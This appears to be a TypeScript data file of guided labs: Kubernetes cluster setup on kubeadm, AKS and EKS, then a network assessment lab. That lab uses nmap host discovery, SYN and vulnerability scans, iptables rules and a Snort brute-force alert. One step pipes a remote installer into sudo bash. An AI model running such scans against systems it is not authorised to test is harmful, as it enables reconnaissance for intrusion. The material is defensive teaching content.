    objective: 'Implement a "Default Deny" policy and create explicit allow-lists for cross-service traffic.',
    steps: [
      { id: '1', title: 'Enforce Default Deny', instruction: 'Apply a policy that blocks all ingress and egress traffic by default in the target namespace.', summary: 'Zero-trust baseline.', whyNeeded: 'A default-deny posture ensures that no service can communicate unless explicitly authorized, mitigating the impact of a compromised pod.', pillarConnection: 'Security',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: networking.k8s.io/v1\nkind: NetworkPolicy\nmetadata:\n  name: default-deny-all\nspec:\n  podSelector: {}\n  policyTypes:\n  - Ingress\n  - Egress\nEOF', explanation: 'Isolates the namespace by blocking all traffic.' } ], checkCommand: 'kubectl get netpol default-deny-all', expectedOutput: 'default-deny-all' },
      { id: '2', title: 'Authorize App Traffic', instruction: 'Create a policy that allows the web frontend to communicate only with the API backend.', summary: 'Least-privilege routing.', whyNeeded: 'Restricting service communication to known dependencies reduces the internal attack surface of the cluster.', pillarConnection: 'Security',
        commands: [ { text: 'kubectl apply -f - <<EOF\napiVersion: networking.k8s.io/v1\nkind: NetworkPolicy\nmetadata:\n  name: allow-web-to-api\nspec:\n  podSelector:\n    matchLabels:\n      app: api-backend\n  ingress:\n  - from:\n    - podSelector:\n        matchLabels:\n          app: web-frontend\nEOF', explanation: 'Explicitly allows traffic from the frontend to the backend.' } ], checkCommand: 'kubectl get netpol allow-web-to-api', expectedOutput: 'allow-web-to-api' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },

  // ─── Kubernetes Cluster Setup Labs ───────────────────────────────────────
  {
    projectId: 'k8s-kubeadm',
    environment: 'kubernetes',
    steps: [
      {
        id: '1',
        title: 'System Prerequisites',
        instruction: 'Update the system, install transport dependencies, and disable swap — required by kubelet.',
        summary: 'Prepare the host OS for Kubernetes.',
        whyNeeded: 'kubelet refuses to start when swap is enabled. The transport packages allow apt to consume HTTPS-hosted Kubernetes repositories.',
        pillarConnection: 'Reliability — correct baseline system state is non-negotiable before a control plane can start.',
        commands: [
        { text: 'sudo apt-get update', explanation: 'Installs HTTPS transport and certificate utilities needed to add signed Kubernetes package repos. (Part 1)' },
        { text: 'sudo apt-get install -y apt-transport-https ca-certificates curl gpg', explanation: 'Installs HTTPS transport and certificate utilities needed to add signed Kubernetes package repos. (Part 2)' },
        { text: 'sudo swapoff -a', explanation: 'Disables swap immediately and comments it out of /etc/fstab so it stays off after reboots. (Part 1)' },
        { text: 'sudo sed -i \'/ swap / s/^\\(.*\\)$/#\\1/g\' /etc/fstab', explanation: 'Disables swap immediately and comments it out of /etc/fstab so it stays off after reboots. (Part 2)' }
        ],
        checkCommand: 'free | grep -i swap | awk \'{print $2}\'',
        expectedOutput: '0'
      },
      {
        id: '2',
        title: 'Install containerd Runtime',
        instruction: 'Add the Docker GPG key and repo, install containerd.io, and enable it as a system service.',
        summary: 'Install the CRI-compliant container runtime.',
        whyNeeded: 'Kubernetes requires a CRI-compliant container runtime. containerd is the recommended default for kubeadm and is maintained by the CNCF.',
        pillarConnection: 'Operational Excellence — selecting the right runtime ensures compatibility with future kubeadm upgrades.',
        commands: [
        { text: 'curl -fsSL https://download.docker.com/linux/ubuntu/gpg | sudo gpg --dearmor -o /etc/apt/keyrings/docker.gpg', explanation: 'Downloads and stores the Docker/containerd GPG signing key.' },
        { text: 'echo "deb [arch=$(dpkg --print-architecture) signed-by=/etc/apt/keyrings/docker.gpg] https://download.docker.com/linux/ubuntu $(lsb_release -cs) stable" | sudo tee /etc/apt/sources.list.d/docker.list', explanation: 'Adds the official Docker apt repository.' },
        { text: 'sudo apt-get update', explanation: 'Installs containerd and enables it as a systemd service that starts on boot. (Part 1)' },
        { text: 'sudo apt-get install -y containerd.io', explanation: 'Installs containerd and enables it as a systemd service that starts on boot. (Part 2)' },
        { text: 'sudo systemctl enable --now containerd', explanation: 'Installs containerd and enables it as a systemd service that starts on boot. (Part 3)' }
        ],
        checkCommand: 'systemctl is-active containerd',
        expectedOutput: 'active'
      },
      {
        id: '3',
        title: 'Enable Kernel Modules & Networking',
        instruction: 'Load overlay and br_netfilter kernel modules and enable IPv4 forwarding — required for pod networking.',
        summary: 'Configure the kernel for Kubernetes networking.',
        whyNeeded: 'overlay is needed by containerd for layered filesystem. br_netfilter makes iptables see bridged traffic. ip_forward lets packets route between pods across nodes.',
        pillarConnection: 'Reliability — missing kernel settings silently break pod-to-pod traffic in ways that are hard to debug.',
        commands: [
        { text: 'sudo modprobe overlay', explanation: 'Loads required kernel modules immediately without a reboot. (Part 1)' },
        { text: 'sudo modprobe br_netfilter', explanation: 'Loads required kernel modules immediately without a reboot. (Part 2)' },
        { text: 'printf \'overlay\\nbr_netfilter\\n\' | sudo tee /etc/modules-load.d/k8s.conf', explanation: 'Persists the modules so they load automatically after reboots.' },
        { text: 'printf \'net.bridge.bridge-nf-call-iptables=1\\nnet.bridge.bridge-nf-call-ip6tables=1\\nnet.ipv4.ip_forward=1\\n\' | sudo tee /etc/sysctl.d/k8s.conf', explanation: 'Enables bridge netfilter and IP forwarding, then applies all sysctl settings immediately. (Part 1)' },
        { text: 'sudo sysctl --system', explanation: 'Enables bridge netfilter and IP forwarding, then applies all sysctl settings immediately. (Part 2)' }
        ],
        checkCommand: 'sysctl net.ipv4.ip_forward',
        expectedOutput: 'net.ipv4.ip_forward = 1'
      },
      {
        id: '4',
        title: 'Install kubeadm, kubelet & kubectl',
        instruction: 'Add the Kubernetes v1.29 apt repo, install the three core binaries, and pin their versions.',
        summary: 'Install Kubernetes tooling.',
        whyNeeded: 'kubeadm bootstraps the cluster, kubelet manages pods on each node, kubectl is the user CLI. Pinning with apt-mark hold prevents unplanned upgrades that can break the control plane.',
        pillarConnection: 'Operational Excellence — pinned versions prevent uncontrolled upgrades that can silently break the control plane.',
        commands: [
        { text: 'curl -fsSL https://pkgs.k8s.io/core:/stable:/v1.29/deb/Release.key | sudo gpg --dearmor -o /etc/apt/keyrings/kubernetes-apt-keyring.gpg', explanation: 'Downloads and stores the Kubernetes package signing key.' },
        { text: 'echo \'deb [signed-by=/etc/apt/keyrings/kubernetes-apt-keyring.gpg] https://pkgs.k8s.io/core:/stable:/v1.29/deb/ /\' | sudo tee /etc/apt/sources.list.d/kubernetes.list', explanation: 'Adds the Kubernetes v1.29 stable apt repository.' },
        { text: 'sudo apt-get update', explanation: 'Installs all three binaries and pins them to prevent automatic upgrades. (Part 1)' },
        { text: 'sudo apt-get install -y kubelet kubeadm kubectl', explanation: 'Installs all three binaries and pins them to prevent automatic upgrades. (Part 2)' },
        { text: 'sudo apt-mark hold kubelet kubeadm kubectl', explanation: 'Installs all three binaries and pins them to prevent automatic upgrades. (Part 3)' }
        ],
        checkCommand: 'kubeadm version -o short',
        expectedOutput: 'v1.29'
      },
      {
        id: '5',
        title: 'Initialize the Control Plane',
        instruction: 'Run kubeadm init to bootstrap the Kubernetes control plane with a Calico-compatible pod CIDR.',
        summary: 'Bootstrap the Kubernetes control plane.',
        whyNeeded: 'kubeadm init creates the API server, controller manager, scheduler, and etcd. The --pod-network-cidr=192.168.0.0/16 flag is specifically required by Calico CNI.',
        pillarConnection: 'Reliability — the CIDR choice must match the CNI to avoid pod routing failures.',
        commands: [
          { text: 'sudo kubeadm init --pod-network-cidr=192.168.0.0/16 2>&1 | tee kubeadm-init.log', explanation: 'Bootstraps the control plane and saves the full output — including the worker node join command — to a log file.' }
        ],
        checkCommand: 'grep -c "Your Kubernetes control-plane has initialized" kubeadm-init.log',
        expectedOutput: '1'
      },
      {
        id: '6',
        title: 'Configure kubectl Access',
        instruction: 'Copy the admin kubeconfig to your home directory and set correct ownership so kubectl can reach the cluster without sudo.',
        summary: 'Wire kubectl to the new cluster.',
        whyNeeded: 'kubeadm writes the cluster credentials to /etc/kubernetes/admin.conf as root. This step copies it to ~/.kube/config with your user ownership so kubectl works as a regular user.',
        pillarConnection: 'Security — user-owned kubeconfig avoids running kubectl as root, following the principle of least privilege.',
        commands: [
        { text: 'mkdir -p $HOME/.kube', explanation: 'Creates ~/.kube/, copies the admin config, and sets ownership to the current user — all in one chained command. (Part 1)' },
        { text: 'sudo cp -i /etc/kubernetes/admin.conf $HOME/.kube/config', explanation: 'Creates ~/.kube/, copies the admin config, and sets ownership to the current user — all in one chained command. (Part 2)' },
        { text: 'sudo chown $(id -u):$(id -g) $HOME/.kube/config', explanation: 'Creates ~/.kube/, copies the admin config, and sets ownership to the current user — all in one chained command. (Part 3)' }
        ],
        checkCommand: 'kubectl cluster-info',
        expectedOutput: 'Kubernetes control plane is running'
      },
      {
        id: '7',
        title: 'Install Calico CNI',
        instruction: 'Apply the Calico network plugin manifest so pods can route traffic across the cluster.',
        summary: 'Enable pod networking with Calico.',
        whyNeeded: 'Without a CNI plugin all pods remain in Pending state. Calico is a production-grade Layer 3 CNI that supports NetworkPolicies and scales to thousands of nodes.',
        pillarConnection: 'Reliability — a missing CNI is the most common reason a freshly bootstrapped cluster stays broken.',
        commands: [
          { text: 'kubectl apply -f https://raw.githubusercontent.com/projectcalico/calico/v3.27.0/manifests/calico.yaml', explanation: 'Deploys all Calico components — DaemonSet, controllers, and CRDs — in one apply.' },
          { text: 'kubectl get pods -n kube-system', explanation: 'Watch calico-node and calico-kube-controllers pods reach Running state before proceeding.' }
        ],
        checkCommand: 'kubectl get nodes',
        expectedOutput: 'Ready'
      },
      {
        id: '8',
        title: 'Untaint & Run a Test Pod',
        instruction: 'Remove the control-plane NoSchedule taint so workloads can run on this single node, then verify with a test pod.',
        summary: 'Smoke-test the fully operational cluster.',
        whyNeeded: 'By default kubeadm taints the control-plane node to prevent workload scheduling. On a single-node cluster you must remove this taint. A test pod confirms the scheduler, CNI, and container runtime all work end-to-end.',
        pillarConnection: 'Operational Excellence — a smoke test after bootstrap catches issues before real workloads land.',
        commands: [
          { text: 'kubectl taint nodes --all node-role.kubernetes.io/control-plane-', explanation: 'Removes the NoSchedule taint from all nodes, allowing pods to be scheduled on the control-plane node.' },
          { text: 'kubectl run nginx-test --image=nginx --restart=Never', explanation: 'Deploys a simple nginx pod to verify the scheduler, CNI, and container runtime are all functional.' },
          { text: 'kubectl get pods -o wide', explanation: 'Confirms the pod reached Running state and shows which node it was scheduled on.' }
        ],
        checkCommand: 'kubectl get pod nginx-test --no-headers | awk \'{print $3}\'',
        expectedOutput: 'Running'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'k8s-aks',
    environment: 'kubernetes',
    steps: [
      {
        id: '1',
        title: 'Install Azure CLI',
        instruction: 'Download and run the official Microsoft Azure CLI installer for Debian/Ubuntu.',
        summary: 'Get the az CLI on your machine.',
        whyNeeded: 'The Azure CLI (az) is the primary tool for provisioning and managing AKS clusters. All subsequent provisioning steps depend on it being authenticated.',
        pillarConnection: 'Operational Excellence — CLI-driven provisioning is repeatable, scriptable, and version-controlled.',
        commands: [
          { text: 'curl -sL https://aka.ms/InstallAzureCLIDeb | sudo bash', explanation: 'Downloads and runs the official Microsoft installer script for Azure CLI on Debian/Ubuntu systems.' },
          { text: 'az version', explanation: 'Confirms the installation succeeded and prints the CLI version.' }
        ],
        checkCommand: 'az version --query \'"azure-cli"\' -o tsv',
        expectedOutput: '2.'
      },
      {
        id: '2',
        title: 'Login to Azure',
        instruction: 'Authenticate the CLI with your Azure account using device-code flow.',
        summary: 'Authenticate to Azure.',
        whyNeeded: 'Every az command makes authenticated API calls to Azure Resource Manager. Without login all resource operations return 401 errors.',
        pillarConnection: 'Security — device-code login avoids storing credentials in shell history or environment variables.',
        commands: [
          { text: 'az login --use-device-code', explanation: 'Opens a device code flow — visit the URL shown and enter the code to sign in from any browser.' },
          { text: 'az account show --query "{name:name,id:id}" -o table', explanation: 'Confirms which subscription is active and will be billed for new resources.' }
        ],
        checkCommand: 'az account show --query "state" -o tsv',
        expectedOutput: 'Enabled'
      },
      {
        id: '3',
        title: 'Create Resource Group',
        instruction: 'Create an Azure resource group to hold all AKS cluster resources in one logical container.',
        summary: 'Create the resource group.',
        whyNeeded: 'Resource groups are the fundamental organizational unit in Azure. A dedicated group makes it easy to audit costs, apply policies, and delete the entire cluster with one command later.',
        pillarConnection: 'Cost Optimization — a dedicated resource group makes cluster tear-down a single az group delete command.',
        commands: [
          { text: 'az group create --name k8s-rg --location eastus', explanation: 'Creates a resource group named k8s-rg in the East US region — change location to match your nearest Azure region.' }
        ],
        checkCommand: 'az group show --name k8s-rg --query "properties.provisioningState" -o tsv',
        expectedOutput: 'Succeeded'
      },
      {
        id: '4',
        title: 'Provision AKS Cluster',
        instruction: 'Create a 2-node AKS cluster with monitoring enabled and auto-generated SSH keys.',
        summary: 'Provision the managed Kubernetes cluster.',
        whyNeeded: 'AKS manages the control plane automatically — you only pay for and manage the worker nodes. --enable-addons monitoring wires Azure Monitor for containers out of the box.',
        pillarConnection: 'Cost Optimization — managed control plane means zero admin overhead and no VM cost for the master nodes.',
        commands: [
          { text: 'az aks create --resource-group k8s-rg --name myAKSCluster --node-count 2 --enable-addons monitoring --generate-ssh-keys', explanation: 'Provisions a 2-node AKS cluster with Azure Monitor integration and auto-generated SSH keys. Takes approximately 3-5 minutes.' }
        ],
        checkCommand: 'az aks show --resource-group k8s-rg --name myAKSCluster --query "provisioningState" -o tsv',
        expectedOutput: 'Succeeded'
      },
      {
        id: '5',
        title: 'Get Credentials (az aks get-credentials)',
        instruction: 'Download the AKS cluster credentials and merge them into your kubeconfig so kubectl can connect.',
        summary: 'Wire kubectl to AKS.',
        whyNeeded: 'az aks get-credentials fetches the cluster endpoint and certificate bundle and merges them into ~/.kube/config. This is the AKS equivalent of the kubeadm kubeconfig setup step.',
        pillarConnection: 'Security — credentials are scoped to your Azure identity — no static long-lived passwords or certificate files to rotate manually.',
        commands: [
          { text: 'az aks get-credentials --resource-group k8s-rg --name myAKSCluster', explanation: 'Downloads and merges the AKS cluster credentials into ~/.kube/config and sets it as the active context.' },
          { text: 'kubectl config current-context', explanation: 'Confirms kubectl is now pointed at the AKS cluster context.' }
        ],
        checkCommand: 'kubectl config current-context',
        expectedOutput: 'myAKSCluster'
      },
      {
        id: '6',
        title: 'Verify Cluster Nodes',
        instruction: 'Confirm both worker nodes are Ready and the API server is reachable.',
        summary: 'Confirm cluster health.',
        whyNeeded: 'Nodes take a few minutes to register and reach Ready state after provisioning. This step is a mandatory gate before deploying workloads.',
        pillarConnection: 'Reliability — never deploy production workloads until all nodes show Ready.',
        commands: [
          { text: 'kubectl get nodes -o wide', explanation: 'Lists all nodes with their status, IP addresses, roles, and Kubernetes version.' },
          { text: 'kubectl cluster-info', explanation: 'Confirms the AKS API server endpoint and CoreDNS are reachable from your local machine.' }
        ],
        checkCommand: 'kubectl get nodes --no-headers | grep -c Ready',
        expectedOutput: '2'
      },
      {
        id: '7',
        title: 'Deploy & Expose a Test Workload',
        instruction: 'Run a sample pod and expose it via an Azure Load Balancer to confirm end-to-end connectivity.',
        summary: 'End-to-end workload smoke test.',
        whyNeeded: 'A LoadBalancer service on AKS provisions an Azure Load Balancer automatically. This validates the node pool, CNI networking, and Azure LB integration all work together.',
        pillarConnection: 'Reliability — smoke-testing the full deployment path (scheduler → pod → service → LB) catches misconfiguration before real workloads arrive.',
        commands: [
          { text: 'kubectl run nginx-test --image=nginx --port=80 --restart=Never', explanation: 'Deploys a simple nginx pod to validate scheduling and container image pulling on the AKS node pool.' },
          { text: 'kubectl expose pod nginx-test --type=LoadBalancer --port=80 --name=nginx-svc', explanation: 'Creates an Azure Load Balancer service with a public IP pointing to the pod.' },
          { text: 'kubectl get pods,svc -o wide', explanation: 'Shows pod Running status and the external IP assigned by Azure (may take ~2 minutes to appear).' }
        ],
        checkCommand: 'kubectl get pod nginx-test --no-headers | awk \'{print $3}\'',
        expectedOutput: 'Running'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'k8s-eks',
    environment: 'kubernetes',
    steps: [
      {
        id: '1',
        title: 'Install AWS CLI v2',
        instruction: 'Download and install the official AWS CLI v2 for Linux x86_64.',
        summary: 'Install the AWS CLI.',
        whyNeeded: 'The AWS CLI is required to configure credentials, interact with EKS APIs, and run aws eks update-kubeconfig. eksctl also depends on it for authentication.',
        pillarConnection: 'Operational Excellence — CLI-driven infrastructure is auditable and reproducible compared to console clicks.',
        commands: [
        { text: 'curl "https://awscli.amazonaws.com/awscli-exe-linux-x86_64.zip" -o "awscliv2.zip"', explanation: 'Downloads and unzips the official AWS CLI v2 installation bundle. (Part 1)' },
        { text: 'unzip awscliv2.zip', explanation: 'Downloads and unzips the official AWS CLI v2 installation bundle. (Part 2)' },
        { text: 'sudo ./aws/install', explanation: 'Installs the CLI system-wide under /usr/local/aws-cli and confirms the installed version. (Part 1)' },
        { text: 'aws --version', explanation: 'Installs the CLI system-wide under /usr/local/aws-cli and confirms the installed version. (Part 2)' }
        ],
        checkCommand: 'aws --version',
        expectedOutput: 'aws-cli'
      },
      {
        id: '2',
        title: 'Install eksctl',
        instruction: 'Download the eksctl binary — the official CLI tool for creating and managing Amazon EKS clusters.',
        summary: 'Install eksctl.',
        whyNeeded: 'eksctl abstracts dozens of AWS API calls (VPC, subnets, IAM roles, CloudFormation, EC2 node groups) into a single create-cluster command, dramatically reducing setup complexity.',
        pillarConnection: 'Operational Excellence — eksctl handles IAM role creation and VPC provisioning automatically, eliminating common manual setup errors.',
        commands: [
        { text: 'ARCH=amd64', explanation: 'Detects your OS and CPU architecture, then downloads the correct eksctl release archive. (Part 1)' },
        { text: 'PLATFORM=$(uname -s)_$ARCH', explanation: 'Detects your OS and CPU architecture, then downloads the correct eksctl release archive. (Part 2)' },
        { text: 'curl -sLO "https://github.com/eksctl-io/eksctl/releases/latest/download/eksctl_${PLATFORM}.tar.gz"', explanation: 'Detects your OS and CPU architecture, then downloads the correct eksctl release archive. (Part 3)' },
        { text: 'tar -xzf eksctl_${PLATFORM}.tar.gz -C /tmp', explanation: 'Extracts the binary to /tmp, moves it to /usr/local/bin (in PATH), and confirms the version. (Part 1)' },
        { text: 'sudo mv /tmp/eksctl /usr/local/bin', explanation: 'Extracts the binary to /tmp, moves it to /usr/local/bin (in PATH), and confirms the version. (Part 2)' },
        { text: 'eksctl version', explanation: 'Extracts the binary to /tmp, moves it to /usr/local/bin (in PATH), and confirms the version. (Part 3)' }
        ],
        checkCommand: 'eksctl version',
        expectedOutput: '0.'
      },
      {
        id: '3',
        title: 'Configure AWS Credentials',
        instruction: 'Configure your AWS Access Key ID, Secret Access Key, and default region so CLI tools can authenticate.',
        summary: 'Authenticate the AWS CLI.',
        whyNeeded: 'eksctl and aws CLI commands authenticate using credentials stored in ~/.aws/credentials. Without valid credentials all API calls return 403 (AccessDenied) errors.',
        pillarConnection: 'Security — use IAM user credentials with the minimum required permissions (AmazonEKSClusterPolicy, EC2, IAM) rather than root account keys.',
        commands: [
          { text: 'aws configure', explanation: 'Interactive prompt: enter your AWS Access Key ID, Secret Access Key, default region (e.g. us-east-1), and output format (json).' },
          { text: 'aws sts get-caller-identity', explanation: 'Verifies credentials are valid by returning your AWS Account ID, User ID, and ARN.' }
        ],
        checkCommand: 'aws sts get-caller-identity --query "Account" --output text',
        expectedOutput: '1'
      },
      {
        id: '4',
        title: 'Create EKS Cluster',
        instruction: 'Use eksctl to provision a managed EKS cluster with a 2-node t3.medium node group.',
        summary: 'Provision the managed EKS cluster.',
        whyNeeded: 'eksctl creates the VPC, public/private subnets, IAM roles, CloudFormation stacks, and the EKS control plane. A managed node group means AWS handles node AMI updates and replacement.',
        pillarConnection: 'Reliability — managed node groups automatically replace unhealthy nodes, improving cluster resilience with zero manual intervention.',
        commands: [
          { text: 'eksctl create cluster --name my-eks-cluster --region us-east-1 --nodegroup-name standard-workers --node-type t3.medium --nodes 2 --nodes-min 1 --nodes-max 4 --managed', explanation: 'Provisions the EKS control plane and a 2-node managed group (takes approximately 15-20 minutes to complete).' }
        ],
        checkCommand: 'eksctl get cluster --name my-eks-cluster --region us-east-1 --output json | python3 -c "import sys,json; print(json.load(sys.stdin)[0][\'Status\'])"',
        expectedOutput: 'ACTIVE'
      },
      {
        id: '5',
        title: 'Update kubeconfig (aws eks update-kubeconfig)',
        instruction: 'Use the AWS CLI to download EKS cluster credentials and merge them into ~/.kube/config.',
        summary: 'Wire kubectl to EKS.',
        whyNeeded: 'aws eks update-kubeconfig writes the cluster endpoint, CA certificate, and a token generator command to ~/.kube/config. kubectl then calls aws to generate short-lived tokens for each request — no static credentials stored.',
        pillarConnection: 'Security — per-request short-lived tokens are more secure than long-lived certificate-based credentials.',
        commands: [
          { text: 'aws eks update-kubeconfig --region us-east-1 --name my-eks-cluster', explanation: 'Downloads cluster endpoint and credentials and sets the active kubectl context to the EKS cluster.' },
          { text: 'kubectl config current-context', explanation: 'Confirms kubectl is now pointed at the EKS cluster context.' }
        ],
        checkCommand: 'kubectl config current-context',
        expectedOutput: 'my-eks-cluster'
      },
      {
        id: '6',
        title: 'Verify Cluster & Nodes',
        instruction: 'Check that both managed nodes are Ready and the EKS control plane is reachable.',
        summary: 'Confirm cluster health.',
        whyNeeded: 'EKS nodes take time to register with the control plane after creation. Verifying all nodes are Ready before deploying workloads prevents scheduling failures.',
        pillarConnection: 'Reliability — node health verification is a mandatory gate before any production deployment.',
        commands: [
          { text: 'kubectl get nodes -o wide', explanation: 'Lists all managed worker nodes with their IPs, OS version, Kubernetes version, and Ready status.' },
          { text: 'kubectl cluster-info', explanation: 'Confirms the EKS API server endpoint and CoreDNS are accessible from your local machine.' }
        ],
        checkCommand: 'kubectl get nodes --no-headers | grep -c Ready',
        expectedOutput: '2'
      },
      {
        id: '7',
        title: 'Deploy & Expose a Test Workload',
        instruction: 'Deploy a sample application and expose it via an AWS Load Balancer to validate end-to-end cluster functionality.',
        summary: 'End-to-end cluster smoke test.',
        whyNeeded: 'A LoadBalancer service on EKS automatically provisions an AWS Classic Load Balancer. This validates the node networking, routing, and AWS LB integration all work together end-to-end.',
        pillarConnection: 'Reliability — a smoke test covering the full path (API server → EC2 node → ALB) validates the production-ready state of the cluster.',
        commands: [
          { text: 'kubectl create deployment hello-app --image=gcr.io/google-samples/hello-app:1.0 --replicas=2', explanation: 'Deploys a 2-replica Hello World app to test pod scheduling across both worker nodes.' },
          { text: 'kubectl expose deployment hello-app --type=LoadBalancer --port=8080', explanation: 'Creates an AWS Classic Load Balancer that routes external traffic to the deployment.' },
          { text: 'kubectl get pods,svc -o wide', explanation: 'Shows pod distribution across nodes and the ELB DNS hostname (may take ~2 minutes to provision).' }
        ],
        checkCommand: 'kubectl get deployment hello-app --no-headers | awk \'{print $2}\'',
        expectedOutput: '2/2'
      },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  }
];

const cybersecLabs: LabContent[] = [
  {
    projectId: '125',
    environment: 'cybersec-network',
    description: 'Perform a full network vulnerability assessment using industry-standard scanning and firewall/IDS configuration techniques.',
    objective: 'Discover hosts, scan ports, identify vulnerabilities, harden the firewall, deploy IDS rules, and generate a security report.',
    missionNumber: 1,
    totalMissions: 6,
    xpReward: 350,
    steps: [
      {
        id: 'step-1',
        title: 'Host Discovery',
        instruction: 'Run a ping sweep across the target subnet to discover live hosts.',
        summary: 'Map the live attack surface.',
        whyNeeded: 'You cannot assess what you cannot see — host discovery is the first phase of any network assessment.',
        pillarConnection: 'Security — asset inventory is the foundation of every control framework.',
        commands: [
          { text: 'nmap -sn 192.168.1.0/24', explanation: 'Ping sweep: discovers live hosts without port scanning.' }
        ],
        checkCommand: 'netsec_host_discovery',
        expectedOutput: 'hosts_discovered'
      },
      {
        id: 'step-2',
        title: 'Port Scanning',
        instruction: 'Perform a SYN scan on discovered hosts to enumerate open ports and services.',
        summary: 'Enumerate exposed services.',
        whyNeeded: 'Open ports are potential entry points — knowing what is exposed is critical before hardening.',
        pillarConnection: 'Security — attack surface reduction starts with knowing what is open.',
        commands: [
          { text: 'nmap -sS -sV -O 192.168.1.10', explanation: 'SYN scan with service/OS detection.' }
        ],
        checkCommand: 'netsec_port_scan',
        expectedOutput: 'ports_scanned'
      },
      {
        id: 'step-3',
        title: 'Vulnerability Scanning',
        instruction: 'Run an NSE vulnerability scan to identify known CVEs on open services.',
        summary: 'Identify exploitable weaknesses.',
        whyNeeded: 'CVE data links open services to known exploits — prioritising remediation requires this mapping.',
        pillarConnection: 'Security — vulnerability management reduces mean time to remediation.',
        commands: [
          { text: 'nmap --script vuln 192.168.1.10', explanation: 'Runs Nmap vulnerability scripts against the target.' }
        ],
        checkCommand: 'netsec_vuln_scan',
        expectedOutput: 'vulns_identified'
      },
      {
        id: 'step-4',
        title: 'Firewall Rule Configuration',
        instruction: 'Add iptables rules to drop unnecessary inbound traffic and allow only required ports.',
        summary: 'Restrict the attack surface.',
        whyNeeded: 'Firewall rules are the primary control to block unauthorised access to open ports.',
        pillarConnection: 'Security — defence in depth starts at the network boundary.',
        commands: [
          { text: 'iptables -A INPUT -p tcp --dport 22 -j ACCEPT', explanation: 'Allow SSH.' },
          { text: 'iptables -A INPUT -p tcp --dport 80 -j ACCEPT', explanation: 'Allow HTTP.' },
          { text: 'iptables -A INPUT -j DROP', explanation: 'Drop all other inbound traffic.' }
        ],
        checkCommand: 'netsec_firewall_rule',
        expectedOutput: 'firewall_configured'
      },
      {
        id: 'step-5',
        title: 'IDS Rule Deployment',
        instruction: 'Write a Snort rule to alert on SSH brute-force attempts.',
        summary: 'Detect active threats in real time.',
        whyNeeded: 'Firewalls block known-bad; IDS detects novel or permitted-but-suspicious traffic patterns.',
        pillarConnection: 'Security — continuous monitoring enables rapid incident response.',
        commands: [
          { text: 'echo \'alert tcp any any -> $HOME_NET 22 (msg:"SSH brute force"; threshold:type both,track by_src,count 5,seconds 60; sid:1000001;)\' >> /etc/snort/rules/local.rules', explanation: 'Adds a Snort rule alerting on >5 SSH attempts in 60 s from the same source.' }
        ],
        checkCommand: 'netsec_ids_rule',
        expectedOutput: 'ids_rule_added'
      },
      {
        id: 'step-6',
        title: 'Security Report',
        instruction: 'Generate and review the assessment summary report.',
        summary: 'Document findings for stakeholders.',
